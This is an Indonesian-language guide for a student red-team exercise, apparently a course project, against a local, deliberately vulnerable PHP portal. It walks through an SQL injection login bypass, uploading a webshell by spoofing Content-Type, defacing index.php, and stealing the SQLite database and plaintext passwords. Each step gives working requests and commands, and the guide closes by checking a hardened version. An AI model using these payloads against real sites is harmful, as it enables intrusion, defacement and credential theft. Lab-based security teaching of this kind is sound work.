# 🔥 Burp Suite Attack Guide — Red Team 2

> **Skenario:** Serangan penuh ke `v1-vulnerable` (PHP) — dari recon sampai defacement.
> **Timeline:** Kelvin upload webshell → Ali ambil alih & deface.
> 
> Semua langkah dibuat **manual & realistis** — bukan cuma prototipe. Lo beneran jadi hacker.

---

## 📡 PERSIAPAN

### 1. Tools
- **Burp Suite Community Edition** (terinstall di Kali Linux / bisa download dari [portswigger.net](https://portswigger.net/burp/communitydownload))
- **Browser** (Firefox/Chrome dengan proxy diarahkan ke Burp `127.0.0.1:8080`)
- **Target:** `http://127.0.0.1:8000` (atau URL tunnel dari Alya)

### 2. Setup Proxy
1. Buka Burp Suite → tab **Proxy** → **Intercept** → pastikan `Intercept is on`
2. Set browser proxy ke `127.0.0.1:8080`
3. Install **Burp Certificate** di browser (opsional, untuk HTTPS):
   - Buka `http://burpsuite` di browser
   - Download CA Certificate → Import ke browser trusted store

### 3. Konfigurasi Target Scope
1. Burp → tab **Target** → **Site map**
2. Klik kanan → **Add to scope**
3. Masukkan: `http://127.0.0.1:8000`

---

## 🔍 FASE 1: RECONNAISSANCE (Adit)

### 1.1 Mapping Endpoint
Buka browser biasa (tanpa Burp), jelajahi target:
```
GET http://127.0.0.1:8000/             → Halaman utama (index.php)
GET http://127.0.0.1:8000/login.php    → Halaman login staf
```
Di Burp tab **Target** → **Site map**, lo akan lihat semua URL yang pernah diakses.

### 1.2 Analisis Form Upload
1. Akses `http://127.0.0.1:8000/login.php`
2. Login normal dulu (opsional untuk lihat dashboard):
   - Username: `admin`
   - Password: `AdminKampus#2026`
3. Masuk ke `dashboard.php`
4. Di dashboard, lihat form "Unggah Media":
   ```
   <input type="file" accept=".jpg,.jpeg,.png" />
   ```
   **Catatan:** `accept=".jpg,.jpeg,.png"` **hanya validasi di browser!** Bisa di-bypass dengan Burp Suite.

### 1.3 Inspeksi Source Code (DevTools)
1. Klik kanan → **Inspect** → tab **Network**
2. Upload file gambar biasa, lihat request-nya:
   ```
   POST /upload.php
   Content-Type: multipart/form-data
   ```
3. Response: `{"status":"ok","saved_as":"namafile.jpg","url":"uploads/namafile.jpg"}`
4. Coba akses file yang terupload: `http://127.0.0.1:8000/uploads/namafile.jpg` → ✅ Muncul

**Kesimpulan Recon:** 
- Upload endpoint: `POST /upload.php`
- Hanya divalidasi di sisi client (HTML `accept` attribute)
- File disimpan di folder `uploads/` dan **bisa diakses langsung**
- Nama file **tidak diubah** — artinya PHP file bisa dieksekusi!

---

## 💉 FASE 2: SQLi LOGIN BYPASS (Kelvin)

### 2.1 Intercept Login Request
1. Burp → tab **Proxy** → **Intercept** → ON
2. Buka `http://127.0.0.1:8000/login.php`
3. Isi form bebas (contoh: username=`test`, password=`test`)
4. Klik **Masuk**
5. Burp akan menangkap request:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=test&password=test
```

### 2.2 Modify Payload — SQL Injection
Di Burp, ubah body request menjadi:

```http
POST /login.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded
Content-Length: 29

username=admin' --&password=x
```

Penjelasan payload:
- `admin'` → tutup string username
- ` --` → comment out sisa query SQL (termasuk pengecekan password)
- `password=x` → nilai dummy, tidak akan dicek karena di-comment

### 2.3 Forward & Verifikasi
1. Klik **Forward** di Burp
2. Response: `HTTP/1.1 302 Found` + `Location: dashboard.php`
3. Matikan Intercept
4. Di browser, lo sekarang MASUK KE DASHBOARD sebagai **Bagian Akademik**!

**🎉 SQLi Login Bypass BERHASIL!**

---

## 🐚 FASE 3: UPLOAD WEB SHELL (Kelvin)

**Ini bagian Kelvin:** Upload `webshell.php` dengan Content-Type spoofing.

### 3.1 Siapkan Intercept
1. Burp → **Intercept** → ON
2. Di dashboard, scroll ke **"Unggah Media"**
3. Pilih file `webshell.php` dari folder `red-team-poc/`
4. (Browser akan memperingatkan format tidak sesuai — ignore, tetep pilih)
5. Klik **Unggah Berkas**
6. Burp akan menangkap request!

### 3.2 Request Asli (Ditangkap Burp)
```http
POST /upload.php HTTP/1.1
Host: 127.0.0.1:8000
Cookie: PHPSESSID=xxxxxxxxxxxxx
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: application/x-php         <-- INI YANG DICEK SERVER!

<?php ... kode webshell ... ?>
------WebKitFormBoundaryXXXX--
```

### 3.3 Modified Request — Spoof Content-Type
Di Burp, ubah `Content-Type` dari `application/x-php` menjadi `image/jpeg`:

```http
POST /upload.php HTTP/1.1
Host: 127.0.0.1:8000
Cookie: PHPSESSID=xxxxxxxxxxxxx
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryXXXX

------WebKitFormBoundaryXXXX
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: image/jpeg              <-- SPOOFED! Server ngira ini gambar

<?php ... kode webshell ... ?>
------WebKitFormBoundaryXXXX--
```

### 3.4 Forward & Verifikasi
1. Klik **Forward**
2. Response: `{"status":"ok","saved_as":"webshell.php","url":"uploads/webshell.php"}`
3. Buka `http://127.0.0.1:8000/uploads/webshell.php`
4. **Web Shell interface muncul!** ⚡

**🎉 Web Shell berhasil diupload!** Sekarang lo bisa execute command di server.

---

## 💀 FASE 4: DEFACEMENT — ALI AMBIL ALIH (Ali)

**Ini klimaks-nya!** Setelah Kelvin upload webshell, **lo (Ali) yang eksekusi defacing**.

### 4.1 Buka Web Shell
Buka browser, akses:
```
http://127.0.0.1:8000/uploads/webshell.php
```

Akan muncul **terminal-style web shell** dengan file manager.

### 4.2 Jelajahi Struktur File Server
Di web shell, lo bisa:
- Lihat folder: klik `..` untuk naik direktori
- `index.php` → halaman utama target
- `login.php`, `dashboard.php` → file aplikasi
- `portal.db` → database SQLite (bisa didownload & dianalisis!)

### 4.3 Buka & Edit index.php
1. Di file manager web shell, cari file **`index.php`** (biasanya di `/` atau naik 1 level dari `uploads/`)
2. Klik nama file → masuk mode **editor**
3. Text editor akan muncul dengan isi asli `index.php`

### 4.4 Suntikkan Deface Page
1. Di terminal baru, buka file `red-team-poc/deface_page.html`
2. **Copy SELURUH isinya** (Ctrl+A → Ctrl+C)
3. Balik ke web shell editor
4. **Hapus semua isi index.php** → **Paste deface page** (Ctrl+V)
5. Klik tombol **💾 Save & Overwrite**

### 4.5 Verifikasi — Momen Kemenangan!
1. Buka tab baru, akses `http://127.0.0.1:8000/`
2. **BOOM! 💥** Halaman utama berubah total:
   - Matrix rain background
   - Glitch text "HACKED BY RED TEAM 2"
   - Skull ASCII animation
   - Typing text "We are Red Team 2. We are legion."
   - Nama anggota Red Team 2

**🎉🔥 DEFACEMENT BERHASIL! LO BARUSAN NGE-HACK WEBSITE BENERAN!**

---

## 🗄️ FASE 5: DATA EXFILTRATION — Lutfi Ambil Alih!

**Setelah Ali deface, Lutfi masuk buat curi database!** Ini ngebuktiin bahwa dampaknya bukan cuma deface (rusak tampilan), tapi juga **DATA BREACH**!

### 5.1 Via Tool `db_exfil.py` (Otomatis)
```bash
cd red-team-poc
python3 db_exfil.py http://127.0.0.1:8000
```

Tool ini otomatis:
1. Download `portal.db` dari server via webshell
2. Parse database SQLite → ekstrak semua tabel
3. Bongkar username & password (PLAINTEXT!)
4. Simpan hasil ke `stolen_credentials.txt`

### 5.2 Via Web Shell Manual (Lebih Keren!)
1. Buka webshell di browser: `http://127.0.0.1:8000/uploads/webshell.php`
2. Di command bar, jalankan:
   ```bash
   base64 ../portal.db
   ```
3. Copy output base64 → decode → simpan sebagai `stolen_portal.db`
4. Buka dengan SQLite browser:
   ```bash
   sqlite3 stolen_portal.db "SELECT * FROM users"
   ```

### 5.3 Hasil Exfiltration
```
  ╔══════════════════════════════════════════════╗
  ║  🔓 KREDENSIAL TEREKSPOSE!                  ║
  ╚══════════════════════════════════════════════╝

  👤 ID: 1
     Username : admin
     Password : AdminKampus#2026  ← PLAINTEXT!
     Role     : admin
     Nama     : Bagian Akademik

  👤 ID: 2
     Username : dosen
     Password : DosenKPL#2026  ← PLAINTEXT!
     Role     : editor
     Nama     : Koordinator KPL
```

**🗄️ DATA EXFILTRATION BERHASIL! Lutfi barusan ngebuktiin data breach!**

---

## 🎬 ALTERNATIF: Via Burp Suite Repeater (Advanced)

Buat yang pengen lebih pro, gak perlu web shell UI:

### Dengan Burp Repeater:
1. Burp → tab **Repeater**
2. Kirim request ke web shell dengan parameter overwrite:

```http
POST /uploads/webshell.php?action=overwrite&file=../index.php HTTP/1.1
Host: 127.0.0.1:8000
Content-Type: application/x-www-form-urlencoded

content=<!DOCTYPE html>...DEFACE CONTENT...
```

Atau lebih brutal lagi, langsung via terminal:

```bash
curl -X POST "http://127.0.0.1:8000/uploads/webshell.php?action=overwrite&file=../index.php" \
  -d "content=$(cat red-team-poc/deface_page.html)"
```

---

## 🔁 FASE 5: VERIFIKASI v2-HARDENED (Andi)

### Test ke v2-hardened:
1. Alya switch ke `v2-hardened` (`./run_v2.sh`)
2. Jalankan serangan yang sama via Burp Suite atau PoC script:

```bash
python3 red-team-poc/poc_deface.py http://127.0.0.1:8000
```

### Hasil yang diharapkan:
| Tahap | v2 Result |
|-------|-----------|
| SQLi Login Bypass | ❌ Ditolak (HTTP 401) — `SQLI_ATTEMPT` terdeteksi |
| Upload Web Shell | ❌ Ditolak (HTTP 403) — `BLOCKED_UPLOAD` magic bytes fail |
| Upload PNG Valid | ✅ Berhasil — disimpan sebagai UUID di `safe_uploads/` |
| Defacement | ❌ Gagal — index.php integrity INTACT |

### Cek SOC Dashboard:
Buka `http://127.0.0.1:8000/soc.php` — semua serangan tercatat!

---

## 📋 RINGKASAN PERAN

| Fase | Pelaku | Tools | Hasil |
|------|--------|-------|-------|
| 1. Recon | **Adit** | DevTools, Burp Target | Mapping endpoint, identifikasi celah |
| 2. SQLi Bypass | **Kelvin** | Tool `sqli_login.py` / Burp Intercept | Session admin didapat! |
| 3. Upload Webshell | **Arsa** | Tool `upload_webshell.py` / Burp Intercept | `webshell.php` live di server! |
| 4. **DEFACE** | **Ali** 🔥 | **Web Shell UI / Burp Repeater** | **index.php ditimpa, halaman berubah!** |
| 5. **DATA EXFIL** | **Lutfi** 🗄️ | **Tool `db_exfil.py` / Web Shell** | **Database dicuri, kredensial terbongkar!** |
| 6. Verifikasi v2 | **Andi** | Tool `test_normal_upload.py` | Semua serangan ke v2 gagal & tercatat |

---

## ⚠️ ETIKA & BATASAN
- **HANYA** untuk lingkungan `localhost` milik Tim 2
- **JANGAN PERNAH** gunakan teknik ini ke website orang lain tanpa izin tertulis
- Ini adalah **simulasi akademik** untuk pembelajaran keamanan siber
- Semua aktivitas di luar lingkungan Tim 2 adalah **ILEGAL**
